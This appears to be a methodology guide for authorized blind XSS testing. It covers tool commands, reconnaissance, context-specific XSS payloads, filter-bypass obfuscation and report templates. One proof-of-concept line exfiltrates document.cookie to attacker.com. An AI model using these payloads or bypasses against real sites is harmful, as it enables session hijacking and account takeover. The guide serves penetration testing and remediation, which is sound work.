# 🎯 Advanced Testing Methodology Guide

This guide provides comprehensive methodologies for blind XSS testing at different levels.

## Table of Contents
1. [Testing Levels](#testing-levels)
2. [Pre-Engagement](#pre-engagement)
3. [Reconnaissance](#reconnaissance)
4. [Testing Phases](#testing-phases)
5. [Payload Selection](#payload-selection)
6. [Result Analysis](#result-analysis)
7. [Reporting](#reporting)

---

## Testing Levels

### Level 1: Basic Testing (Beginners)
**Time**: 30-60 minutes  
**Scope**: Single endpoint with known parameters

```bash
# Test a simple contact form
python3 bxss_advanced.py \
    --target "https://example.com/contact" \
    --params "name,email,message" \
    --callback-domain your.xss.ht \
    --methods POST \
    --threads 3
```

**What to look for:**
- HTTP 200 responses
- Callback hits within minutes
- Error messages revealing filters

### Level 2: Intermediate Testing
**Time**: 2-4 hours  
**Scope**: Multiple endpoints with parameter discovery

```bash
# Auto-discover and test parameters
python3 bxss_advanced.py \
    --urls-file targets.txt \
    --fuzz-params common_params.txt \
    --callback-domain your.xss.ht \
    --methods "GET,POST" \
    --json \
    --threads 10 \
    --delay 0.5
```

**What to look for:**
- Unusual response times
- Different behavior across endpoints
- Callbacks from unexpected sources

### Level 3: Advanced Testing (Experts)
**Time**: Full day assessment  
**Scope**: Complete application with all features

```bash
# Comprehensive assessment
python3 bxss_advanced.py \
    --urls-file all_endpoints.txt \
    --fuzz-params \
    --payloads-dir ./custom_payloads/ \
    --methods "GET,POST,PUT,PATCH,DELETE" \
    --headers "User-Agent,Referer,X-Forwarded-For" \
    --json \
    --obfuscate-domain \
    --listen \
    --port 8080 \
    --proxy http://127.0.0.1:8080 \
    --threads 20 \
    --delay 0.3 \
    --verbose
```

**What to look for:**
- Stored XSS in admin panels
- Reflected XSS in error pages
- DOM-based XSS in SPAs
- Second-order XSS

---

## Pre-Engagement

### 1. Authorization ⚠️
**Critical Requirements:**
- [ ] Written authorization (scope, timeline)
- [ ] Approved testing window
- [ ] Contact person identified
- [ ] Escalation procedures defined
- [ ] Data handling agreement

### 2. Scope Definition
```
In-Scope:
✅ example.com/*
✅ api.example.com/*
✅ admin.example.com/*

Out-of-Scope:
❌ payments.example.com/*
❌ partners.example.com/*
❌ Third-party integrations
```

### 3. Environment Setup
```bash
# Create project structure
mkdir -p bxss-assessment/{results,logs,payloads,wordlists}
cd bxss-assessment

# Setup callback
# Option A: Register at xss.ht
# Option B: Setup VPS with public IP

# Configure proxy (Burp Suite)
# - Set up upstream proxy
# - Enable logging
# - Configure scope
```

---

## Reconnaissance

### Phase 1: Identify Input Points

#### A. Manual Enumeration
1. Browse application normally
2. Fill out all forms
3. Use browser DevTools to inspect:
   - Form fields
   - Hidden inputs
   - AJAX requests
   - WebSocket connections

#### B. Automated Discovery
```bash
# Spider with Burp Suite
# Export endpoints to endpoints.txt

# Or use tools like:
# - gospider
# - hakrawler
# - waybackurls
```

#### C. API Endpoint Discovery
```bash
# Check common paths
/api/v1/
/api/v2/
/v1/
/graphql
/swagger.json
/openapi.json

# Extract from JavaScript
curl -s https://example.com | grep -oP 'https?://[^"]+' | sort -u
```

### Phase 2: Parameter Discovery

#### A. Known Parameters (Quick)
```bash
# Use common parameters
python3 bxss_advanced.py \
    --target "https://example.com/form" \
    --params "$(cat common_params.txt | tr '\n' ',')" \
    --callback-domain your.xss.ht
```

#### B. Automated Discovery (Thorough)
```bash
# Let the tool discover parameters
python3 bxss_advanced.py \
    --target "https://example.com/form" \
    --fuzz-params common_params.txt \
    --callback-domain your.xss.ht \
    --verbose
```

#### C. JavaScript Analysis
```javascript
// Extract parameters from JS files
grep -r "param" *.js
grep -r "data\[" *.js
grep -r "$.ajax" *.js
```

### Phase 3: Context Identification

Identify where input appears:
- [ ] **HTML Body** - `<div>USER_INPUT</div>`
- [ ] **HTML Attribute** - `<div data-user="USER_INPUT">`
- [ ] **JavaScript** - `var x = "USER_INPUT";`
- [ ] **URL** - `https://example.com/?redirect=USER_INPUT`
- [ ] **JSON** - `{"name": "USER_INPUT"}`
- [ ] **Headers** - `Set-Cookie: session=USER_INPUT`
- [ ] **Logs** - Admin panel showing user input

---

## Testing Phases

### Phase 1: Initial Sweep (Quick Win)

**Goal**: Find low-hanging fruit  
**Time**: 30 minutes

```bash
# Test obvious fields with basic payloads
python3 bxss_advanced.py \
    --target "https://example.com/contact" \
    --params "name,email,message,subject" \
    --callback-domain your.xss.ht \
    --methods POST
```

**Monitor:**
- Immediate callbacks (reflected XSS)
- Error messages
- Response time anomalies

### Phase 2: Deep Testing (Comprehensive)

**Goal**: Test all discovered endpoints  
**Time**: 2-4 hours

```bash
# Test all endpoints with all methods
python3 bxss_advanced.py \
    --urls-file discovered_endpoints.txt \
    --fuzz-params \
    --methods "GET,POST,PUT,PATCH,DELETE" \
    --callback-domain your.xss.ht \
    --threads 10
```

### Phase 3: Context-Specific Testing

#### A. Form Fields
```bash
python3 bxss_advanced.py \
    --target "https://example.com/profile" \
    --params "bio,about,description,notes" \
    --callback-domain your.xss.ht
```

#### B. API Endpoints
```bash
python3 bxss_advanced.py \
    --target "https://api.example.com/v1/users" \
    --json \
    --params "username,email,bio" \
    --methods "POST,PUT,PATCH" \
    --callback-domain your.xss.ht
```

#### C. Headers
```bash
python3 bxss_advanced.py \
    --target "https://example.com" \
    --headers "User-Agent,Referer,X-Forwarded-For" \
    --callback-domain your.xss.ht
```

### Phase 4: Delayed Testing (Stored XSS)

**Goal**: Catch delayed execution  
**Time**: 24-48 hours monitoring

```bash
# Run comprehensive test
python3 bxss_advanced.py \
    --urls-file all_inputs.txt \
    --fuzz-params \
    --callback-domain your.xss.ht \
    --listen \
    --port 8080

# Keep callback server running
# Monitor for delayed hits:
# - Admin panels (next login)
# - Email notifications
# - PDF reports
# - Analytics dashboards
# - Backup systems
```

---

## Payload Selection

### Strategy 1: Start Simple

```
Basic → HTML Entity → URL Encoded → Advanced
```

```bash
# Round 1: Basic payloads
<script>fetch('//{callback_domain}/?id={uuid}')</script>

# Round 2: If blocked, try encoding
&lt;script&gt;fetch('//...')&lt;/script&gt;

# Round 3: Advanced evasion
<script>eval(atob('ZmV0Y2g=')+'...')</script>
```

### Strategy 2: Context-Based

#### HTML Context
```html
<script>fetch('//callback')</script>
<img src=x onerror=fetch`//callback`>
<svg/onload=fetch`//callback`>
```

#### Attribute Context
```html
" onload="fetch('//callback')
' onload='fetch('//callback')
`onload`fetch`//callback`
```

#### JavaScript Context
```javascript
';fetch('//callback');//
";fetch('//callback');//
`+fetch`//callback`+`
```

#### JSON Context
```json
{"name": "</script><script>fetch('//callback')</script>"}
{"name": "\u003cscript\u003efetch('//callback')\u003c/script\u003e"}
```

### Strategy 3: Filter Bypass

#### Technique A: Character Substitution
```javascript
// Instead of: fetch
<script>window['fet'+'ch']('...')</script>
<script>self[8680439..toString(36)]('...')</script>
<script>eval(String.fromCharCode(102,101,116,99,104,40,...))</script>
```

#### Technique B: Case Variations
```html
<ScRiPt>fetch('...')</sCrIpT>
<sCrIpT>fetch('...')</ScRiPt>
```

#### Technique C: Comment Insertion
```html
<script>fe/**/tch('...')</script>
<script>fe<!---->tch('...')</script>
```

---

## Result Analysis

### 1. Immediate Analysis (During Testing)

**Monitor in Real-Time:**
```bash
# Terminal 1: Run tests
python3 bxss_advanced.py --listen --port 9000 ...

# Terminal 2: Watch logs
tail -f logs/callbacks_*.log | grep "HIT"

# Terminal 3: Watch for patterns
watch -n 1 'ls -lh results/'
```

### 2. Post-Test Analysis

#### A. Review Hits
```bash
# Check hits file
cat results/hits_*.json | jq '.hits[] | {payload_id, source_ip, user_agent}'

# Look for patterns
cat results/hits_*.json | jq '.hits[] | .source_ip' | sort | uniq -c
```

#### B. Analyze Results
```bash
# Status code distribution
cat results/results_*.json | jq '.summary.status_codes'

# Errors encountered
cat results/results_*.json | jq '.summary.errors'

# Response times
cat results/results_*.json | jq '.results[] | select(.response_time > 5)'
```

#### C. Generate Report
```bash
# Open HTML report
xdg-open results/report_*.html

# Or on Mac
open results/report_*.html
```

### 3. Verification

For each hit, verify:
1. **Reproduce manually** - Can you trigger it again?
2. **Check context** - Where does it execute?
3. **Assess impact** - What data is accessible?
4. **Test exploitation** - Can you exfiltrate data?

---

## Reporting

### Executive Summary Template

```markdown
# Blind XSS Assessment Report

## Executive Summary

**Target**: example.com  
**Test Date**: 2026-01-28  
**Tester**: Your Name  
**Severity**: High

### Findings Summary
- **Critical**: 2 (Stored XSS in admin panel)
- **High**: 5 (Reflected XSS in multiple forms)
- **Medium**: 3 (DOM-based XSS)
- **Low**: 1 (Header injection)

### Key Vulnerabilities
1. Admin dashboard reflects user input without sanitization
2. Contact form stores malicious payloads
3. User profile bio field executes JavaScript

### Business Impact
- Account takeover risk
- Data theft possibility
- Reputation damage potential
```

### Technical Details Template

```markdown
## Vulnerability #1: Stored XSS in Profile Bio

**Severity**: Critical  
**CVSS**: 9.0 (AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N)

### Description
The profile bio field does not sanitize user input, allowing
stored JavaScript execution.

### Location
- URL: https://example.com/profile/edit
- Parameter: `bio`
- Method: POST

### Proof of Concept
1. Navigate to profile edit page
2. Enter payload in bio field:
   ```html
   <script>fetch('//attacker.com?c='+document.cookie)</script>
   ```
3. Save profile
4. View profile page
5. Observe callback to attacker.com

### Impact
- Session hijacking
- Account takeover
- Privilege escalation

### Remediation
1. Implement output encoding
2. Use Content Security Policy
3. Validate input server-side
4. Implement HttpOnly cookies

### References
- OWASP XSS Prevention Cheat Sheet
- CWE-79: Cross-site Scripting
```

### Remediation Priority

```
CRITICAL → Immediate (24-48 hours)
HIGH → Urgent (1 week)
MEDIUM → Important (2 weeks)
LOW → Standard (1 month)
```

---

## Best Practices Checklist

### Before Testing
- [ ] Written authorization obtained
- [ ] Scope clearly defined
- [ ] Testing window confirmed
- [ ] Contact person available
- [ ] Backup/rollback plan ready

### During Testing
- [ ] Monitor for unintended impacts
- [ ] Document all findings
- [ ] Keep detailed logs
- [ ] Respect rate limits
- [ ] Stay within scope

### After Testing
- [ ] Generate comprehensive report
- [ ] Provide remediation guidance
- [ ] Verify fixes (retest)
- [ ] Clean up test data
- [ ] Archive evidence securely

---

## Common Pitfalls to Avoid

1. **Testing Production Without Permission**
   - Always get authorization
   - Use staging environments when possible

2. **Ignoring Rate Limits**
   - Start with low thread count
   - Increase gradually if stable

3. **Missing Delayed Callbacks**
   - Keep callback server running 48+ hours
   - Check logs for patterns

4. **Poor Documentation**
   - Screenshot everything
   - Save all payloads used
   - Record reproduction steps

5. **Overlooking Context**
   - Test different user roles
   - Check different pages/features
   - Look for second-order XSS

---

## Additional Resources

- **OWASP XSS Guide**: https://owasp.org/www-community/attacks/xss/
- **PortSwigger Web Security Academy**: https://portswigger.net/web-security/cross-site-scripting
- **HackerOne Reports**: Search for "blind XSS" reports
- **Bug Bounty Programs**: Practice on authorized platforms

---

**Remember: Always test ethically and responsibly!** 🔐
